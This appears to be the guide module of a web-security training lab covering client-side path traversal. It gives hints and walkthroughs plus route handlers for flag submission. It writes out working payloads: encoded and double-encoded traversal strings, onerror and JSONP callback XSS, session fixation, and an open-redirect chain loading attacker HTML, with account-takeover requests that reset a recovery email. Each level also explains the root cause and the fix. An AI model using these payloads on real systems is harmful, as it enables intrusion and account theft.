import { json, api, asset } from './http.js';
import { trackHint, trackWalkthrough, trackSolved, progressOf } from './tracker.js';
import { FLAGS } from './flags.js';

// Guide text is plain text. Backtick spans mark inline code; the widget renders
// them as <code> elements with textContent, never as HTML.
export const LEVEL_GUIDES = {
  level1: {
    title: 'Level 1 · Identify and trigger CSPT',
    objective: 'Make the invoice viewer request an internal API route it was never meant to reach, and read the training marker it returns.',
    hints: [
      'Load `invoice-1001` and compare your input with the path in the request log. Where does your value end up?',
      'Your value becomes a path segment under `/api/docs/`. A `..` segment removes the preceding segment when the browser resolves the URL, before the request is sent.',
      'The shipped bundle (`/assets/bundle.js` and its source map) lists the API surface. Search for `/api/internal/`; one route is a legacy billing audit endpoint.',
    ],
    walkthrough: {
      steps: [
        'Open `/assets/bundle.js.map` and search the original modules for `/api/`. Besides `/api/docs/`, the client lists several `/api/internal/` routes; the legacy billing audit endpoint is `/api/internal/invoice-audit` (not every listed route still exists).',
        'Enter `../internal/invoice-audit` as the document name and load it. The client builds `/api/docs/../internal/invoice-audit`.',
        'The browser resolves the dot segment, so the request log shows `/api/internal/invoice-audit` as the requested path. The response contains the billing audit records and the training marker.',
      ],
      payload: '../internal/invoice-audit',
      rootCause: 'User input is concatenated into a fetch path. URL resolution happens inside the browser, so `..` changes which endpoint answers.',
      fix: 'Map known document names to fixed API paths and reject everything else; enforce the same allowlist on the server against the path it routes.',
    },
  },

  level2: {
    title: 'Level 2 · CSPT into an HTML sink',
    objective: 'Reach a stored note through the template loader and get its markup to execute in the app origin.',
    hints: [
      'Two sinks matter here: the request path and what happens to the response. Review the client source.',
      'The response is inserted with `innerHTML`. Another endpoint stores rendered HTML notes: `/api/notes/vendor-update`.',
      'Markup inserted with `innerHTML` does not run `<script>` tags, but error handlers on elements do. Traverse one level up from `/api/templates/` into `notes/`.',
    ],
    walkthrough: {
      steps: [
        'Load `welcome` to confirm the template loader inserts the response as HTML.',
        'Enter `../notes/vendor-update`. The client requests `/api/templates/../notes/vendor-update`, which the browser resolves to `/api/notes/vendor-update`.',
        'The note contains an image whose `onerror` handler fetches the level flag and writes it into the banner, proving script execution in the app origin.',
      ],
      payload: '../notes/vendor-update',
      rootCause: 'A traversable fetch path feeds an `innerHTML` sink, so any reachable endpoint that returns HTML becomes script execution.',
      fix: 'Serve JSON and render it with `textContent`; if HTML is required, sanitize server-side with a maintained library and add a strict CSP. Also allowlist the template names.',
    },
  },

  level3: {
    title: 'Level 3 · Bypass a dot filter',
    objective: 'Get past the client filter that rejects `..` and read `/api/internal/diagnostics`.',
    hints: [
      'The filter runs on the literal characters you typed. URL resolution happens later, inside `fetch`.',
      'The WHATWG URL parser treats percent-encoded dots (`%2e`) as dot segments while normalizing the path.',
      'The internal diagnostics route is `/api/internal/diagnostics`. Spell the traversal without a literal `..`.',
    ],
    walkthrough: {
      steps: [
        'Try `../internal/diagnostics` and watch the filter block it before any request is sent.',
        'Enter `%2e%2e/internal/diagnostics`. No literal `..` appears, so the filter passes the value through.',
        'While resolving the path, the browser treats `%2e%2e` as a dot segment, so the request becomes `/api/internal/diagnostics` and returns the marker.',
      ],
      payload: '%2e%2e/internal/diagnostics',
      rootCause: 'A blocklist checks the raw string, but the URL parser sees a different representation of the same path.',
      fix: 'Resolve the URL first and require the canonical path to stay in scope, then enforce an exact route allowlist on the server. A client-side filter is UX, never a security control.',
    },
  },

  level4: {
    title: 'Level 4 · CSPT to XSS to ATO',
    objective: 'As the signed-in victim, change the account recovery contact to `attacker@evil.invalid` using only the card preview input.',
    hints: [
      'Sign in as `alice` / `alice` and find the CSPT sink: `/api/cards/<name>`. Its response goes into `innerHTML`.',
      'The stored note `/api/notes/attacker-card` is public HTML and reachable by traversal from the cards route.',
      'The note\'s error handler POSTs to `/api/account/recovery` with the victim\'s cookies. Load it with one `..` segment, then refresh the account.',
    ],
    walkthrough: {
      steps: [
        'Sign in with `alice` / `alice` so the page carries an authenticated session cookie.',
        'Enter `../notes/attacker-card` as the card name. The browser resolves the path to `/api/notes/attacker-card` and the preview inserts it with `innerHTML`.',
        'The note\'s `onerror` handler runs in the app origin and sends a same-origin POST to `/api/account/recovery`, setting the recovery contact to `attacker@evil.invalid`.',
        'Click Refresh account to read the changed recovery contact and the flag.',
      ],
      payload: '../notes/attacker-card',
      rootCause: 'A traversable fetch path feeds an HTML sink, and the recovery contact can be changed with only a session cookie.',
      fix: 'Fix both sinks (allowlisted paths, JSON plus `textContent`) and require the current password or fresh re-authentication before changing recovery details.',
    },
  },

  level5: {
    title: 'Level 5 · Defended profile cards',
    objective: 'Replay the payloads from levels 1–4 against the hardened preview and confirm every attempt is blocked or rendered as text.',
    hints: [
      'Start with the Level 4 payload `../notes/attacker-card` and watch the request log. Does any request leave the client?',
      'The client maps two known names to fixed paths, and the server only routes exact `/api/v2/cards/standard` and `/api/v2/cards/promo`. Which layer stops each attempt?',
      'Even if a path slipped through, responses are JSON rendered with `textContent`, and the CSP blocks inline handlers. Name the defense that stops each payload on its own.',
    ],
    walkthrough: {
      steps: [
        'Load `standard` and `promo` to see the intended behavior: fixed paths, JSON, text rendering.',
        'Enter `../notes/attacker-card`, `../internal/invoice-audit` and `%2e%2e/internal/diagnostics`. Each is rejected as an unknown card before any request is sent, because raw input never becomes part of a path.',
        'Note the remaining layers: the server allowlist, the safe `textContent` sink, `script-src \'self\'` with no inline handlers, and session plus same-origin checks on account mutations. There is no flag; the outcome of each attempt is the lesson.',
      ],
      payload: '../notes/attacker-card',
      rootCause: 'None. This level shows the fixed implementation.',
      fix: 'Allowlist on the client and the server, JSON plus `textContent`, a strict CSP and session-checked mutations — each layer stops the chain independently.',
    },
  },

  cookies: {
    title: 'Level 6 · Cookie planting and session fixation',
    objective: 'From the sibling app on `localhost:57464`, choose a session ID before alice signs in here, then use that same ID as alice. The sibling\'s session check shows a flag once the planted ID is signed in; submit it here.',
    hints: [
      'Cookies are scoped to a host, not a port. What can the sibling app on the same host do to this app\'s cookies?',
      'Review the vulnerable login: it adopts whatever session ID arrives in `lab_session` instead of minting a new one.',
      'Reset state, plant the fixed cookie from the sibling app, sign in here as `alice` / `alice`, then check the session from the sibling app.',
    ],
    walkthrough: {
      steps: [
        'Click Reset lab state so no earlier session interferes.',
        'Open the sibling app and plant the fixed session cookie. The sibling is a different origin but the same host, so the browser sends its `lab_session` cookie to this app too.',
        'Sign in here as `alice` / `alice`. The server finds the planted `lab_session` and stores alice\'s session under that ID without rotating it.',
        'Return to the sibling app and check the session: the ID the attacker chose now reports alice. The session cookie being HttpOnly does not matter, because the attacker never needs to read it.',
      ],
      payload: 'lab_session=<attacker-chosen ID> planted from http://localhost:57464',
      rootCause: 'The login trusts a client-supplied session ID, so an ID chosen before authentication becomes the victim\'s authenticated session.',
      fix: 'Always mint a fresh session ID at login, ignore client-supplied IDs, and validate sessions only against server-side state. Level 7 shows the same attack against that implementation; see `/fixes#cookies` for the full reasoning.',
    },
  },

  'cookies-defended': {
    title: 'Level 7 · Cookie attack, defended',
    objective: 'Run the Level 6 attack against the hardened login and confirm the planted ID never becomes an authenticated session.',
    hints: [
      'Repeat the Level 6 steps exactly and compare which cookie the app sets after sign-in.',
      'The fixed login never consults the supplied ID: it always mints a fresh one and issues `__Host-lab_sid`.',
      'A planted cookie can still break the victim\'s own session. What it cannot do is become authenticated. Check the planted ID from the sibling app.',
    ],
    walkthrough: {
      steps: [
        'Reset state, open the sibling app and plant the fixed cookie again.',
        'Sign in here. The account line shows the new `__Host-lab_sid` cookie (`Secure`, `HttpOnly`, `SameSite=Strict`) with a freshly generated ID.',
        'Check from the sibling app: the planted ID is not authenticated, because the server rotated the session and only trusts its own state.',
      ],
      payload: 'Same as Level 6: plant lab_session from the sibling app, then sign in.',
      rootCause: 'None. Session rotation and server-side validation stop the fixation.',
      fix: 'Rotation and server-side validation are the defenses that stop this attack. `__Host-` blocks domain-scoped overwrites from sibling subdomains, but not a same-host app setting a cookie with the same name and path.',
    },
  },

  proxy: {
    title: 'Level 8 · CSPT behind a reverse proxy',
    objective: 'Through the nginx edge on `localhost:57465`, read `/api/internal/proxy-secret` even though the proxy blocks `/api/internal/*`.',
    hints: [
      'Open this page at `http://localhost:57465/proxy` so requests actually go through the proxy, and inspect what the app receives.',
      'The proxy matches the path after one decode. The app decodes the forwarded path once more and then normalizes dot segments.',
      'Double-encode the dots: the browser leaves `%252e%252e` alone, the proxy turns it into `%2e%2e`, and the app resolves that to `..`. The target is `/api/internal/proxy-secret`.',
    ],
    walkthrough: {
      steps: [
        'Load the page through `http://localhost:57465/proxy` and click Inspect to confirm the `X-Proxy` and `X-Forwarded-For` tells.',
        'Try `%2e%2e/internal/proxy-secret`: the browser normalizes it to `/api/internal/proxy-secret` and the proxy answers 403.',
        'Enter `%252e%252e/internal/proxy-secret`. The proxy sees `/api/docs/%2e%2e/internal/proxy-secret`, which is not under `/api/internal/`, and forwards it.',
        'The app decodes once more and normalizes to `/api/internal/proxy-secret`, returning the secret.',
      ],
      payload: '%252e%252e/internal/proxy-secret',
      rootCause: 'The proxy and the app canonicalize the path differently, and the proxy block is treated as authorization.',
      fix: 'Canonicalize once, identically, at every layer; reject double encoding where it has no legitimate use; enforce the allowlist at the app route, not only at the edge.',
    },
  },

  coop: {
    title: 'Level 9 · COOP isolation',
    objective: 'Open a help window that keeps `window.opener`, so it can read the opener token from this page.',
    hints: [
      'Open `chat` first. The popup reports that its opener is null: `Cross-Origin-Opener-Policy: same-origin` did its job.',
      'COOP protects only the document that sends it. A legacy route, `/compat/help`, is still deployed without the header.',
      'The client checks the resolved path starts with `/help/`. Traverse to `/compat/help` with encoded slashes so the check still sees `/help/`.',
    ],
    walkthrough: {
      steps: [
        'Open `chat` and confirm the isolated popup cannot see its opener.',
        'Enter `..%2fcompat%2fhelp`. The URL parser keeps `%2f` as path text, so the resolved pathname still starts with `/help/` and the check passes.',
        'The server decodes the slashes before routing and serves the legacy help page, which has no COOP header.',
        'That popup keeps `window.opener`, reads the token from this window and writes the flag into the status line.',
      ],
      payload: '..%2fcompat%2fhelp',
      rootCause: 'Isolation depends on every reachable popup route sending COOP, and the popup destination is built from input.',
      fix: 'Open popups with `noopener`, apply COOP to every route a popup can reach, and allowlist popup destinations instead of concatenating input.',
    },
  },

  level10: {
    title: 'Level 10 · Open redirect + CSPT',
    objective: 'Make the viewer\'s fetch follow an open redirect to attacker HTML on `localhost:57464` and execute it in the app origin.',
    hints: [
      'Redirect parameters usually appear as `url`, `next`, `to`, `returnTo`, `continue` or `redirect`. Test the share helpers with an external destination.',
      'One helper takes any absolute URL; another checks only `startsWith(\'/\')`, which still allows `//host`. The sibling origin serves `/evil-html` with permissive CORS.',
      '`fetch` follows redirects by default. Traverse from `/api/docs/` to the open redirect with encoded slashes and pass your destination in the `url` query.',
    ],
    walkthrough: {
      steps: [
        'Click the `/api/redirect?url=…` helper link and confirm it sends you to the sibling origin: it is an open redirect.',
        'Enter `..%2fredirect?url=http%3A%2F%2Flocalhost%3A57464%2Fevil-html`. The encoded slashes pass the client path check, and the server decodes them to `/api/redirect`.',
        'The server answers `302` to the sibling origin. The fetch follows it and reads the CORS-allowed HTML.',
        'The viewer inserts that HTML with `innerHTML`; its error handler runs in the app origin and reports the flag. The `/api/return?to=//localhost:57464/evil-html` variant works too, because the first-character check accepts a protocol-relative URL.',
      ],
      payload: '..%2fredirect?url=http%3A%2F%2Flocalhost%3A57464%2Fevil-html',
      rootCause: 'A CSPT sink reaches an open redirect, so the attacker chooses the final response, which the viewer trusts as HTML.',
      fix: 'Validate redirect destinations by origin and path with `new URL`, never put raw input into `Location`, and reject redirected responses (`response.redirected` or `redirect: \'error\'`).',
    },
  },

  hard1: {
    title: 'H1 · Layered path checks',
    objective: 'Find one document name that passes both the client and the server prefix checks and still reads `/api/internal/hard-secret`.',
    hints: [
      'Both checks look right in isolation. Compare what each one actually inspects: the parsed client pathname versus the raw request path.',
      'The client check runs on the URL parser\'s `pathname`, where encoded slashes are still text. The server decodes percent escapes after its raw-prefix gate, then normalizes dot segments.',
      'Encode the slashes, not the dots.',
    ],
    walkthrough: {
      steps: [
        'Sign in with `alice` / `alice`.',
        'Enter `..%2finternal%2fhard-secret`. The client pathname is `/api/docs-h1/..%2finternal%2fhard-secret`, which starts with `/api/docs-h1/`, so the client check passes.',
        'The raw request path also starts with `/api/docs-h1/`, so the server gate passes. The server then decodes to `/api/docs-h1/../internal/hard-secret` and routes to `/api/internal/hard-secret`.',
      ],
      payload: '..%2finternal%2fhard-secret',
      rootCause: 'The browser does not treat `%2f` as a separator, but the server does after decoding, so both prefix checks inspect a different path than the one routed.',
      fix: 'Decode and normalize once, consistently, then compare canonical paths; reject encoded separators where they have no legitimate use and enforce the allowlist at the app.',
    },
  },

  hard2: {
    title: 'H2 · CSP + script gadget',
    objective: 'Under `script-src \'self\'`, turn the widget loader\'s traversal into script execution that displays the H2 flag.',
    hints: [
      'Inline handlers are blocked by the CSP. Which same-origin URLs return JavaScript? The widget path check has the same encoded-slash weakness as H1.',
      'The legacy endpoint `/api/hard2/jsonp` returns `<cb>({"ok":true});` and does not validate the callback.',
      'Make the callback run your own code and end it with `//` to comment out the trailing call. The flag endpoint `/api/lab/flags/hard2` requires the signed-in session.',
    ],
    walkthrough: {
      steps: [
        'Sign in with `alice` / `alice`.',
        'Write the callback: `(async()=>{const f=await (await fetch(\'/api/lab/flags/hard2\')).json();const b=document.getElementById(\'xss-banner\');b.hidden=false;b.textContent=\'Script executed — \'+f.flag;})()//`.',
        'URL-encode the callback as `cb` and prefix it with the traversal `..%2f..%2fapi%2fhard2%2fjsonp?cb=`. The client sees a path under `/api/widgets/`; the server decodes it to `/api/hard2/jsonp`.',
        'The loader adds a `<script>` whose source is same-origin, so the CSP allows it. The JSONP response runs your callback, which fetches the flag with the session and shows it.',
      ],
      payload: "..%2f..%2fapi%2fhard2%2fjsonp?cb=(async()%3D%3E%7Bconst%20f%3Dawait%20(await%20fetch('%2Fapi%2Flab%2Fflags%2Fhard2')).json()%3Bconst%20b%3Ddocument.getElementById('xss-banner')%3Bb.hidden%3Dfalse%3Bb.textContent%3D'Script%20executed%20%E2%80%94%20'%2Bf.flag%3B%7D)()%2F%2F",
      rootCause: 'CSP `\'self\'` trusts every same-origin script, including a JSONP endpoint that reflects an unvalidated callback.',
      fix: 'Serve JSON, not JSONP (or validate callbacks strictly), fix the encoded-slash path check, and do not rely on CSP as the only control.',
    },
  },

  hard3: {
    title: 'H3 · Legacy endpoint ATO',
    objective: 'Change alice\'s recovery contact to `attacker@evil.invalid` without knowing her password, and read the flag from the response.',
    hints: [
      'The modern endpoint `/api/account/recovery-v2` rejects updates without the current password. Is it the only route that changes the recovery contact?',
      'The legacy mobile route `/api/account/recovery-legacy` accepts only the session. Use the same JSONP widget gadget as H2 (`/api/hard3/jsonp`) to run code in this page.',
      'Your callback should POST JSON `{"recoveryEmail":"attacker@evil.invalid"}` to the legacy route and display the response; end it with `//`.',
    ],
    walkthrough: {
      steps: [
        'Sign in with `alice` / `alice` and confirm the settings form requires the current password.',
        'Write the callback: `(async()=>{const r=await fetch(\'/api/account/recovery-legacy\',{method:\'POST\',headers:{\'Content-Type\':\'application/json\'},body:JSON.stringify({recoveryEmail:\'attacker@evil.invalid\'})});const d=await r.json();const b=document.getElementById(\'xss-banner\');b.hidden=false;b.textContent=\'Legacy endpoint used → \'+d.recoveryEmail+\' — \'+d.flag;})()//`.',
        'URL-encode it as `cb` behind `..%2f..%2fapi%2fhard3%2fjsonp?cb=` and load it as a widget. The same-origin script passes the CSP and runs in the signed-in page.',
        'The POST is same-origin with the HttpOnly session cookie and a valid `Origin`, so the legacy route accepts it and returns the flag.',
      ],
      payload: "..%2f..%2fapi%2fhard3%2fjsonp?cb=(async()%3D%3E%7Bconst%20r%3Dawait%20fetch('%2Fapi%2Faccount%2Frecovery-legacy'%2C%7Bmethod%3A'POST'%2Cheaders%3A%7B'Content-Type'%3A'application%2Fjson'%7D%2Cbody%3AJSON.stringify(%7BrecoveryEmail%3A'attacker%40evil.invalid'%7D)%7D)%3Bconst%20d%3Dawait%20r.json()%3Bconst%20b%3Ddocument.getElementById('xss-banner')%3Bb.hidden%3Dfalse%3Bb.textContent%3D'Legacy%20endpoint%20used%20%E2%86%92%20'%2Bd.recoveryEmail%2B'%20%E2%80%94%20'%2Bd.flag%3B%7D)()%2F%2F",
      rootCause: 'Re-authentication is enforced on the modern API version only; the legacy route predates it. HttpOnly, SameSite and Origin checks do not stop same-origin script.',
      fix: 'Centralize authorization so every API version enforces re-authentication, inventory and retire legacy routes, and remove the JSONP gadget.',
    },
  },
};

const TOTAL_HINTS = 3;
const progress = new Map(); // level id -> { hints: 0..3, walkthrough: boolean }

// Levels with a flag complete by submitting it (or by the widget spotting it on
// the page). Defended levels have no flag: you confirm the defense held.
const LEVEL_FLAGS = {
  level1: FLAGS.level1,
  level2: FLAGS.level2,
  level3: FLAGS.level3,
  level4: FLAGS.level4,
  level5: null,
  cookies: FLAGS.cookies,
  'cookies-defended': null,
  proxy: FLAGS.proxy,
  coop: FLAGS.coop,
  level10: FLAGS.redirect,
  hard1: FLAGS.hard1,
  hard2: FLAGS.hard2,
  hard3: FLAGS.hard3,
};

function guideState(id) {
  const guide = LEVEL_GUIDES[id];
  const state = progress.get(id) ?? { hints: 0, walkthrough: false };
  const tracked = progressOf(id);
  const solved = tracked.status === 'solved' || tracked.status === 'reviewed';
  return {
    id,
    title: guide.title,
    objective: guide.objective,
    hintsUnlocked: state.hints,
    totalHints: TOTAL_HINTS,
    hints: guide.hints.slice(0, state.hints),
    walkthrough: state.walkthrough ? guide.walkthrough : null,
    completion: LEVEL_FLAGS[id] ? 'flag' : 'confirm',
    solved,
    flag: solved ? tracked.flag : null,
  };
}

function update(id, change) {
  const state = progress.get(id) ?? { hints: 0, walkthrough: false };
  progress.set(id, change(state));
}

export const guideRoutes = [
  ['GET /assets/guide.js', asset('guide.js', 'text/javascript')],
  ['POST /api/guide/reset', api((_req, res) => {
    progress.clear();
    res.writeHead(204, { 'Cache-Control': 'no-store' }).end();
  })],
  ...Object.keys(LEVEL_GUIDES).flatMap(id => [
    [`GET /api/guide/${id}`, (_req, res) => json(res, 200, guideState(id))],
    [`POST /api/guide/${id}/hints`, api((req, res) => {
      update(id, state => ({ ...state, hints: Math.min(TOTAL_HINTS, state.hints + 1) }));
      trackHint(req, id, progress.get(id).hints);
      json(res, 200, guideState(id));
    })],
    [`POST /api/guide/${id}/walkthrough`, api((req, res) => {
      update(id, state => ({ ...state, walkthrough: true }));
      trackWalkthrough(req, id);
      json(res, 200, guideState(id));
    })],
    [`POST /api/guide/${id}/submit`, api((req, res, _session, input) => {
      const expected = LEVEL_FLAGS[id];
      const submitted = typeof input.flag === 'string' ? input.flag.trim() : '';
      if (!expected) {
        json(res, 400, { error: 'no_flag_for_level' });
        return;
      }
      const correct = submitted === expected;
      if (correct) trackSolved(req, id, expected);
      json(res, 200, { ...guideState(id), correct, ...(correct ? { solved: true, flag: expected } : {}) });
    }, { body: true })],
    [`POST /api/guide/${id}/complete`, api((req, res) => {
      if (LEVEL_FLAGS[id]) {
        json(res, 400, { error: 'submit_the_flag' });
        return;
      }
      trackSolved(req, id, null);
      json(res, 200, { ...guideState(id), solved: true });
    })],
  ]),
];
